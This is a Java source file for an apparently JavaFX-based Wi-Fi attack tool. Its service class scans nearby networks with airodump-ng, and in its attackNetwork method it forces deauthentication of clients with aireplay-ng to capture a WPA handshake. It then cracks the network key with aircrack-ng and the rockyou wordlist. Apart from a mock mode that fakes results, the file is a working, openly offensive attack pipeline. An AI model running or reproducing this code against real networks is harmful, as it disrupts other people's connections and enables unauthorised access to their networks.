package com.wifi.tool.service;

import com.wifi.tool.MainApp;
import com.wifi.tool.model.WifiNetwork;
import javafx.application.Platform;
import javafx.collections.FXCollections;
import javafx.collections.ObservableList;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileReader;
import java.io.IOException;
import java.io.InputStreamReader;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.List;
import java.util.Random;
import java.util.concurrent.atomic.AtomicBoolean;

public class WifiService {

    private final ObservableList<WifiNetwork> networks = FXCollections.observableArrayList();
    private final AtomicBoolean isScanning = new AtomicBoolean(false);
    private final Random random = new Random();
    private Process currentProcess;

    private final boolean isWindows = System.getProperty("os.name").toLowerCase().contains("win");
    private String interfaceName = "wlan0mon";

    public ObservableList<WifiNetwork> getNetworks() {
        return networks;
    }

    public void startScan() {
        isScanning.set(true);
        networks.clear();
        MainApp.logTerminal("[SCAN] Starting network scan...");

        if (isWindows) {
            MainApp.logTerminal("[SCAN] Running in Windows mode (Mock)");
            startMockScan();
        } else {
            MainApp.logTerminal("[SCAN] Running in Linux mode (Real)");
            new Thread(this::startRealScan).start();
        }
    }

    public void stopScan() {
        MainApp.logTerminal("[SCAN] Stopping scan...");
        isScanning.set(false);
        if (currentProcess != null && currentProcess.isAlive()) {
            currentProcess.destroy();
            MainApp.logTerminal("[SCAN] Process terminated");
        }
    }

    private void startMockScan() {
        Thread scanThread = new Thread(() -> {
            int count = 0;
            while (isScanning.get() && count < 10) {
                try {
                    Thread.sleep(1000);
                    WifiNetwork mockNet = generateMockNetwork();
                    Platform.runLater(() -> {
                        if (networks.stream().noneMatch(n -> n.getBssid().equals(mockNet.getBssid()))) {
                            networks.add(mockNet);
                        }
                    });
                    count++;
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                }
            }
            Platform.runLater(() -> System.out.println("Scan finished (Mock)"));
        });
        scanThread.setDaemon(true);
        scanThread.start();
    }

    private WifiNetwork generateMockNetwork() {
        String[] manufacturers = { "TP-Link", "Netgear", "Asus", "Linksys", "D-Link" };
        String ssid = manufacturers[random.nextInt(manufacturers.length)] + "_" + (1000 + random.nextInt(9000));
        String bssid = String.format("%02X:%02X:%02X:%02X:%02X:%02X",
                random.nextInt(256), random.nextInt(256), random.nextInt(256),
                random.nextInt(256), random.nextInt(256), random.nextInt(256));
        int channel = 1 + random.nextInt(11);
        int power = -40 - random.nextInt(50);
        String enc = random.nextBoolean() ? "WPA2" : "WEP";
        return new WifiNetwork(bssid, ssid, channel, enc, power);
    }

    private void startRealScan() {
        try {
            MainApp.logTerminal("[CMD] iwconfig");
            runCommand("iwconfig");
            
            MainApp.logTerminal("[CMD] sudo airmon-ng check kill");
            runCommand("sudo", "airmon-ng", "check", "kill");
            
            MainApp.logTerminal("[CMD] sudo airmon-ng start " + interfaceName);
            ProcessBuilder airmonPb = new ProcessBuilder("sudo", "airmon-ng", "start", interfaceName);
            airmonPb.redirectErrorStream(true);
            Process airmonProc = airmonPb.start();
            StringBuilder airmonOutput = new StringBuilder();
            BufferedReader airmonReader = new BufferedReader(new InputStreamReader(airmonProc.getInputStream()));
            String line;
            while ((line = airmonReader.readLine()) != null) {
                MainApp.logTerminal("  " + line);
                airmonOutput.append(line).append("\n");
            }
            int airmonExit = airmonProc.waitFor();
            String output = airmonOutput.toString();
            if (airmonExit != 0 || output.contains("does not exist") || output.contains("doesn't exist") || output.contains("No such device")) {
                String errorMsg = "Failed to start monitor mode on " + interfaceName + ". Interface may not exist or wireless adapter not found.";
                MainApp.logTerminal("[ERROR] " + errorMsg);
                throw new RuntimeException(errorMsg);
            }

            File csvFile = new File("/tmp/scan_results-01.csv");
            if (csvFile.exists()) {
                csvFile.delete();
                MainApp.logTerminal("[SCAN] Cleared old scan results");
            }

            MainApp.logTerminal("[CMD] sudo airodump-ng --band abg -w /tmp/scan_results --output-format csv " + interfaceName);
            ProcessBuilder pb = new ProcessBuilder("sudo", "airodump-ng", "--band", "abg", "-w", "/tmp/scan_results",
                    "--output-format", "csv", interfaceName);
            pb.redirectErrorStream(true);
            currentProcess = pb.start();
            MainApp.logTerminal("[SCAN] Airodump-ng started, monitoring for networks...");

            while (isScanning.get() && currentProcess.isAlive()) {
                if (csvFile.exists()) {
                    List<WifiNetwork> parsed = parseCsv(csvFile);
                    Platform.runLater(() -> {
                        for (WifiNetwork net : parsed) {
                            if (networks.stream().noneMatch(n -> n.getBssid().equals(net.getBssid()))) {
                                networks.add(net);
                                MainApp.logTerminal("[NETWORK] Found: " + net.getEssid() + " (" + net.getBssid() + ") - CH:" + net.getChannel() + " PWR:" + net.getPower() + " ENC:" + net.getEncryption());
                            }
                        }
                    });
                }
                Thread.sleep(2000);
            }
            MainApp.logTerminal("[SCAN] Scan completed");
        } catch (Exception e) {
            String errorMsg = "Error during scan: " + e.getMessage();
            MainApp.logTerminal("[ERROR] " + errorMsg);
            e.printStackTrace();
            Platform.runLater(() -> {
                networks.add(new WifiNetwork("ERROR", e.getMessage(), 0, "ERR", 0));
                showError("Scan Error", errorMsg);
            });
        }
    }

    private List<WifiNetwork> parseCsv(File file) {
        List<WifiNetwork> list = new ArrayList<>();
        try (BufferedReader br = new BufferedReader(new FileReader(file))) {
            String line;
            boolean section1 = true;
            while ((line = br.readLine()) != null) {
                if (line.trim().isEmpty())
                    continue;
                if (line.startsWith("Station MAC")) {
                    section1 = false;
                    continue;
                }

                if (section1 && line.contains(",")) {
                    String[] parts = line.split(",");
                    if (parts.length > 13) {
                        try {
                            String bssid = parts[0].trim();
                            if (bssid.equals("BSSID"))
                                continue;
                            int channel = Integer.parseInt(parts[3].trim());
                            int power = Integer.parseInt(parts[8].trim());
                            String enc = parts[5].trim();
                            String ssid = parts[13].trim();
                            list.add(new WifiNetwork(bssid, ssid, channel, enc, power));
                        } catch (Exception ignored) {
                        }
                    }
                }
            }
        } catch (Exception e) {
        }
        return list;
    }

    private int runCommand(String... cmd) throws IOException, InterruptedException {
        ProcessBuilder pb = new ProcessBuilder(cmd);
        pb.redirectErrorStream(true);
        Process p = pb.start();
        BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String line;
        while ((line = reader.readLine()) != null) {
            MainApp.logTerminal("  " + line);
        }
        int exitCode = p.waitFor();
        if (exitCode != 0) {
            MainApp.logTerminal("  [Exit code: " + exitCode + "]");
        }
        return exitCode;
    }

    public void attackNetwork(WifiNetwork target, AttackCallback callback) {
        MainApp.logTerminal("[ATTACK] Starting attack on " + target.getEssid());
        if (isWindows) {
            runMockAttack(target, callback);
        } else {
            new Thread(() -> runRealAttack(target, callback)).start();
        }
    }

    private void runMockAttack(WifiNetwork target, AttackCallback callback) {
        Thread attackThread = new Thread(() -> {
            try {
                callback.onProgress("Initializing Interface (Mock)...");
                Thread.sleep(1000);
                callback.onProgress("Targeting " + target.getEssid() + "...");
                Thread.sleep(1500);

                if (target.getEncryption().contains("WEP")) {
                    callback.onFailure("WEP cracking not supported in this demo.");
                    return;
                }

                callback.onProgress("Waiting for Handshake...");
                Thread.sleep(2000);
                callback.onProgress("Handshake Captured! Running Dictionary Attack...");
                Thread.sleep(2000);

                callback.onSuccess("password123");
            } catch (InterruptedException e) {
                callback.onFailure("Interrupted");
            }
        });
        attackThread.setDaemon(true);
        attackThread.start();
    }

    private void runRealAttack(WifiNetwork target, AttackCallback callback) {
        try {
            callback.onProgress("Starting Capture on " + target.getBssid() + "...");
            MainApp.logTerminal("[ATTACK] Target: " + target.getEssid() + " (" + target.getBssid() + ")");

            String capPrefix = "/tmp/capture_" + target.getBssid().replace(":", "");
            MainApp.logTerminal("[CMD] sudo airodump-ng -c " + target.getChannel() + " --bssid " + target.getBssid() + " -w " + capPrefix + " " + interfaceName);
            ProcessBuilder capturePb = new ProcessBuilder("sudo", "airodump-ng",
                    "-c", String.valueOf(target.getChannel()),
                    "--bssid", target.getBssid(),
                    "-w", capPrefix,
                    interfaceName);
            Process capProcess = capturePb.start();

            callback.onProgress("Sending Deauth packets to force handshake...");
            MainApp.logTerminal("[CMD] sudo aireplay-ng --deauth 5 -a " + target.getBssid() + " " + interfaceName);

            ProcessBuilder deauthPb = new ProcessBuilder("sudo", "aireplay-ng",
                    "--deauth", "5",
                    "-a", target.getBssid(),
                    interfaceName);
            Process deauthProc = deauthPb.start();
            deauthProc.waitFor();
            MainApp.logTerminal("[ATTACK] Deauth packets sent");

            Thread.sleep(10000);

            callback.onProgress("Stopping Capture & Starting Crack...");
            capProcess.destroy();
            MainApp.logTerminal("[ATTACK] Capture stopped");

            String capFile = capPrefix + "-01.cap";
            String wordlist = "/usr/share/wordlists/rockyou.txt";
            MainApp.logTerminal("[CMD] aircrack-ng -w " + wordlist + " -e " + target.getEssid() + " -b " + target.getBssid() + " " + capFile);

            ProcessBuilder crackPb = new ProcessBuilder("aircrack-ng",
                    "-w", wordlist,
                    "-e", target.getEssid(),
                    "-b", target.getBssid(),
                    capFile);

            Process crackProcess = crackPb.start();

            BufferedReader reader = new BufferedReader(new InputStreamReader(crackProcess.getInputStream()));
            String line;
            boolean found = false;
            while ((line = reader.readLine()) != null) {
                callback.onProgress("Crack Log: " + line);
                MainApp.logTerminal("  " + line);
                if (line.contains("KEY FOUND!")) {
                    found = true;
                    String key = line.substring(line.indexOf("[") + 1, line.indexOf("]"));
                    MainApp.logTerminal("[SUCCESS] Key found: " + key);
                    callback.onSuccess(key);
                    break;
                }
            }

            if (!found) {
                String msg = "Key not found in wordlist or no handshake captured.";
                MainApp.logTerminal("[FAIL] " + msg);
                callback.onFailure(msg);
            }

        } catch (Exception e) {
            String errorMsg = "Error: " + e.getMessage();
            MainApp.logTerminal("[ERROR] " + errorMsg);
            callback.onFailure(errorMsg);
        }
    }

    public interface AttackCallback {
        void onProgress(String status);

        void onSuccess(String key);

        void onFailure(String reason);
    }

    private void showError(String title, String message) {
        Platform.runLater(() -> {
            javafx.scene.control.Alert alert = new javafx.scene.control.Alert(javafx.scene.control.Alert.AlertType.ERROR);
            alert.setTitle(title);
            alert.setHeaderText(null);
            alert.setContentText(message);
            alert.show();
        });
    }
}
